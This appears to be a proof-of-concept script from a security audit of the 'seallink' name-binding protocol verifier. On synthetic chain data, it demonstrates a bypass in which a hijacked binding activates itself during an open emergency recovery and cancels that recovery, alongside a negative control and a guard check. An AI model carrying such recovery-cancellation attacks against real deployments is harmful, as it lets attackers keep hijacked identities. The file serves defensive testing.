#!/usr/bin/env python3
"""PoC for H-S3-05 (Class I — HIGH):
1-Block Bypass of `D20-FIX-05` (`awaiting_activation` `0x10` Ban) via Phase-1 Step-3
Activation During an Already-Open `pending_rec`, Plus Documentation of Phase-1 / Phase-4b
`step3_u_idx` Spec Gaps.

Proves against unmodified tools/seallink_verifier.py (strict Draft 2020-12 ON):
  1. Bypass 1 (Class I — LIVE EXPLOIT):
     - Rogue 0x13 (B_1 -> B_2) matures at h=749144 (`awaiting_activation = True`).
     - At h_rec=749150, disposer+arbiter open emergency 0x0c rescue onto clean B_3
       (maturing at 749294) while B_2 is STILL unactivated (`awaiting_activation == True`,
       where D20-FIX-05 promises B_2 cannot cancel and may only cancel a *later* 0x0c).
     - At h=749155 (inside the open pending_rec window!), attacker confirms Step-3
       activation on B_2 AND a subsequent 0x10(H_rec) (at 749155 next tx OR 749156).
     - Phase 1 (L7982-8006) clears `awaiting_activation = False` WITHOUT checking
       `pending_rec is None`, so Phase 3 (L8123 -> L7720) ACCEPTS B_2's 0x10(H_rec)
       and CANCELS the emergency 0x0c rescue, letting attacker keep hijacked B_2!
  2. Negative Control: Without Step-3 activation during pending_rec, B_2's 0x10(H_rec)
     at 749155 IS denied by D20-FIX-05 (L7720) and emergency 0x0c cleanly rescues onto B_3!
  3. Sub-check (Class II guards in code): Verify L7722-7730 DOES block same-block
     pre-activation 0x10 at u_idx <= step3_u_idx in Phase 1 (undocumented in SPEC-04 §6.1(3)).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ALL_OPTIONAL_MODULES,
    ChainView,
    Tier1Verifier,
    make_name_history,
    make_segwit_input,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-h-s3-05:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-h-s3-05:{label}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _append_u(
    upds: list[dict[str, Any]],
    name: str,
    pol: dict[str, Any],
    spk_hex: str,
    h: int,
    btimes: dict[str, int],
    txid: str,
    *,
    val: dict[str, Any] | None = None,
    opreturn_hex: str | None = None,
) -> dict[str, Any]:
    val_b = b"{}" if not val else sl.jcs_encode(val)
    prev = upds[-1]
    u: dict[str, Any] = {
        "block_hash": _bh(h),
        "block_time": btimes[str(h)],
        "confirmed_height": h,
        "op": "NAME_UPDATE",
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", bytes.fromhex(spk_hex), name=name.encode(), value=val_b).hex(),
        "owner_policy": pol,
        "prev_input": {"sighash_bytes": [0x01], "txid": prev["txid"], "vout": prev["vout"], "witness_policy": pol},
        "txid": txid,
        "vout": 0,
    }
    if opreturn_hex is not None:
        u["opreturn_hex"] = opreturn_hex
    upds.append(u)
    return u


def main() -> None:
    tip_h = 750000
    now = 1770000000
    blks = {_bh(h): h for h in range(748000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(748000, tip_h + 1)}

    fund_k = _kp("funder")
    fund_txid = _h32("fund")
    ki_o, ki_cred = _kp("iss-o"), _kp("iss-cred")
    kb1, kb2, kb3, k_bs, k_ss = _kp("b1"), _kp("b2"), _kp("b3"), _kp("bs"), _kp("ss")
    kd, ka = _kp("disp"), _kp("arb")
    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk_b, vac_ws = sl.compile_script_policy(vac_pol)
    assert vac_ws is not None
    vac_spk = vac_spk_b.hex()

    ch: dict[str, Any] = {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(748000),
                "block_time": btimes["748000"],
                "confirmed_height": 748000,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1_000_000}},
            }
        },
    }

    def w_in(ptx: str = fund_txid, pv: int = 0, ki: dict[str, Any] = fund_k) -> dict[str, Any]:
        return make_segwit_input(ptx, pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])

    def add_tx(txid: str, h: int, outputs: dict[str, Any], inputs: list[dict[str, Any]] | None = None, opret: str | None = None, version: int | None = None) -> None:
        outs = copy.deepcopy(outputs)
        if opret is not None and "0" not in outs:
            outs["0"] = {"script_pubkey_hex": opret, "value_sat": 0}
        tx: dict[str, Any] = {
            "block_hash": _bh(h),
            "block_time": btimes[str(h)],
            "confirmed_height": h,
            "inputs": inputs if inputs is not None else [w_in()],
            "outputs": outs,
        }
        if version is not None:
            tx["version"] = version
        ch["txs"][txid] = tx

    def add_name(name: str, reg: dict[str, Any], pol: dict[str, Any], val: dict[str, Any], fh: int, uh: int) -> dict[str, Any]:
        rec = make_name_history(name, reg, pol, val, first_height=fh, update_height=uh, firstupdate_self_funded=True)
        for u in rec["updates"]:
            u["block_hash"] = _bh(u["confirmed_height"])
            u["block_time"] = btimes[str(u["confirmed_height"])]
        ch["names"][name] = rec
        return rec

    iss_reg = {"txid": _h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}
    add_name("id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, 748000, 748100)

    bseal_tx, sseal_tx, rseal_tx = _h32("bs"), _h32("ss"), _h32("rs")
    add_tx(bseal_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(sseal_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(rseal_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})

    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
        "claims": {"intended_name": "id/b1", "intended_owner_policy": kb1["owner_pol"]},
        "genesis": GENESIS,
        "issuer": iss_role_pin,
        "name_recovery": {
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "disposer_pk": kd["pk33"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": vac_pol, "txid": rseal_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "person",
        "request_sha256": _h32("req"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": kb1["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_cred["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = _h32("orig-atx")
    add_tx(orig_atx, 748300, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    b1_reg = {"txid": _h32("b1-fu"), "vout": 0}
    b1_obj = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/b1",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kb1["owner_pol"],
        "registration": b1_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    bind_tx = _h32("bind")
    ch["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = bind_tx
    add_tx(bind_tx, 748500, {}, inputs=[w_in(bseal_tx, 0, k_bs)], opret=sl.encode_opreturn(0x0c, sl.object_id(b1_obj), reg_txid_hex=b1_reg["txid"], reg_vout=0).hex())
    b1_rec = add_name("id/b1", b1_reg, kb1["owner_pol"], {"link": {"origin": oid}}, 748400, 748600)

    b2_reg = {"txid": _h32("b2-fu"), "vout": 0}
    offer_tx = _h32("b2-off")
    b2_rec = add_name("id/b2", b2_reg, kb2["owner_pol"], {}, 748700, 748800)
    _append_u(b2_rec["updates"], "id/b2", kb2["owner_pol"], kb2["p2wpkh_spk"], 748900, btimes, offer_tx)
    add_tx(offer_tx, 748900, {"1": {"script_pubkey_hex": kb2["p2wpkh_spk"], "value_sat": 1000}}, inputs=[w_in(b2_rec["updates"][1]["txid"], 0, kb2)], version=0x7100)
    b2_obj = {
        "binding_mode": "voluntary",
        "consent_outpoint": {"txid": offer_tx, "vout": 1},
        "delay_blocks": 144,
        "genesis": GENESIS,
        "name": "id/b2",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kb2["owner_pol"],
        "registration": b2_reg,
        "seq": 2,
        "supersedes_binding_id": sl.object_id(b1_obj),
        "type": "seallink-name-binding/1",
    }
    b2_id = sl.object_id(b2_obj)
    tx13 = _h32("tx13")
    f13 = sl.encode_opreturn(0x13, b2_id, b2_reg_txid_hex=b2_reg["txid"], b2_reg_vout=0, delay_blocks=144).hex()
    prev_b1_tx = b1_rec["updates"][-1]["txid"]
    _append_u(b1_rec["updates"], "id/b1", kb1["owner_pol"], kb1["p2wpkh_spk"], 749000, btimes, tx13, opreturn_hex=f13)
    add_tx(tx13, 749000, {}, inputs=[w_in(prev_b1_tx, 0, kb1), w_in(offer_tx, 1, kb2)], opret=f13, version=0x7100)

    # Emergency 0x0c rescue onto clean B_3 opened at h=749150 (while B_2 is awaiting_activation!)
    b3_reg = {"txid": _h32("b3-fu"), "vout": 0}
    b3_obj = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/b3",
        "network": "main",
        "next_recovery_policy": vac_pol,
        "next_recovery_vout": 1,
        "origin_id": oid,
        "owner_policy": kb3["owner_pol"],
        "registration": b3_reg,
        "seq": 3,
        "supersedes_binding_id": b2_id,
        "type": "seallink-name-binding/1",
    }
    h_rec3 = sl.object_id(b3_obj)
    add_name("id/b3", b3_reg, kb3["owner_pol"], {"link": {"origin": oid}}, 749145, 749146)
    rec_tx = _h32("rec-b3")
    ch["txs"][rseal_tx]["outputs"]["0"]["spent_by_txid"] = rec_tx
    add_tx(
        rec_tx,
        749150,  # opened while B_2 is STILL awaiting_activation! Matures at 749294
        {"1": {"script_pubkey_hex": vac_spk, "value_sat": 1000}},
        inputs=[{"prev_txid": rseal_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}],
        opret=sl.encode_opreturn(0x0c, h_rec3, reg_txid_hex=b3_reg["txid"], reg_vout=0).hex(),
    )

    ob = {
        "name_binding": b1_obj,
        "name_binding_txid": bind_tx,
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
        "recovery_bindings": [b3_obj],
        "voluntary_rebind_bindings": [b2_obj],
    }
    v = Tier1Verifier(
        trusted_origin_issuer_pins=[iss_pin],
        enabled_modules=ALL_OPTIONAL_MODULES,
        enforce_schemas=True,
        require_jsonschema=True,
    )

    # 1. Negative Control: Without Step-3 activation during pending_rec, B_2's 0x10(H_rec3) at 749155 is DENIED -> B_3 rescues!
    ch_neg = copy.deepcopy(ch)
    _append_u(
        ch_neg["names"]["id/b2"]["updates"],
        "id/b2",
        kb2["owner_pol"],
        kb2["p2wpkh_spk"],
        749155,
        btimes,
        _h32("b2-10-unact"),
        opreturn_hex=sl.encode_opreturn(0x10, h_rec3).hex(),
    )
    st_neg, err_neg = v.verify_origin_and_status(ob, ChainView(ch_neg))
    assert err_neg is None and st_neg is not None and st_neg["binding"]["name"] == "id/b3", (st_neg, err_neg)
    print("[PASS] Negative control: unactivated B_2 0x10 denied (D20-FIX-05) -> emergency 0x0c rescues onto id/b3")

    # 2. Exploit (Bypass 1 — Class I): Attacker activates Step 3 on B_2 at h=749155 (DURING open pending_rec!)
    # and cancels emergency 0x0c at h=749155 (next tx) — bypassing D20-FIX-05 against an ALREADY-OPEN 0x0c!
    ch_exp = copy.deepcopy(ch)
    _append_u(
        ch_exp["names"]["id/b2"]["updates"],
        "id/b2",
        kb2["owner_pol"],
        kb2["p2wpkh_spk"],
        749155,
        btimes,
        _h32("b2-s3-during-rec"),
        val={"link": {"origin": oid}},
    )
    _append_u(
        ch_exp["names"]["id/b2"]["updates"],
        "id/b2",
        kb2["owner_pol"],
        kb2["p2wpkh_spk"],
        749155,
        btimes,
        _h32("b2-10-after-s3"),
        opreturn_hex=sl.encode_opreturn(0x10, h_rec3).hex(),
    )
    st_exp, err_exp = v.verify_origin_and_status(ob, ChainView(ch_exp))
    assert err_exp is None and st_exp is not None and st_exp["binding"]["name"] == "id/b2", (st_exp, err_exp)
    assert st_exp["recovery_events"][0]["outcome"] == "cancelled_restored", st_exp["recovery_events"]
    print("[EXPLOIT CONFIRMED — Bypass 1] Phase-1 Step-3 activation DURING open pending_rec clears awaiting_activation and CANCELS pre-existing emergency 0x0c -> attacker retains id/b2!")

    # 3. Class II sub-check (Bypass 2 code guard): Same-tx Step-3 + 0x10 at h=749155 (u_idx == step3_u_idx) IS blocked by L7722-7730!
    ch_b2 = copy.deepcopy(ch)
    _append_u(
        ch_b2["names"]["id/b2"]["updates"],
        "id/b2",
        kb2["owner_pol"],
        kb2["p2wpkh_spk"],
        749155,
        btimes,
        _h32("b2-same-tx-s3-10"),
        val={"link": {"origin": oid}},
        opreturn_hex=sl.encode_opreturn(0x10, h_rec3).hex(),
    )
    st_b2, err_b2 = v.verify_origin_and_status(ob, ChainView(ch_b2))
    assert err_b2 is None and st_b2 is not None and st_b2["binding"]["name"] == "id/b3", (st_b2, err_b2)
    print("[CLASS II SUB-CHECK] Same-tx Phase-1 Step-3+0x10 IS blocked by undocumented L7722-7730 guard -> id/b3 promotes (SPEC-04 §6.1(3) omits step3_u_idx from Phase 1 & Phase 4b).")
    print("ALL H-S3-05 ASSERTIONS PASSED (Class I — HIGH).")


if __name__ == "__main__":
    main()
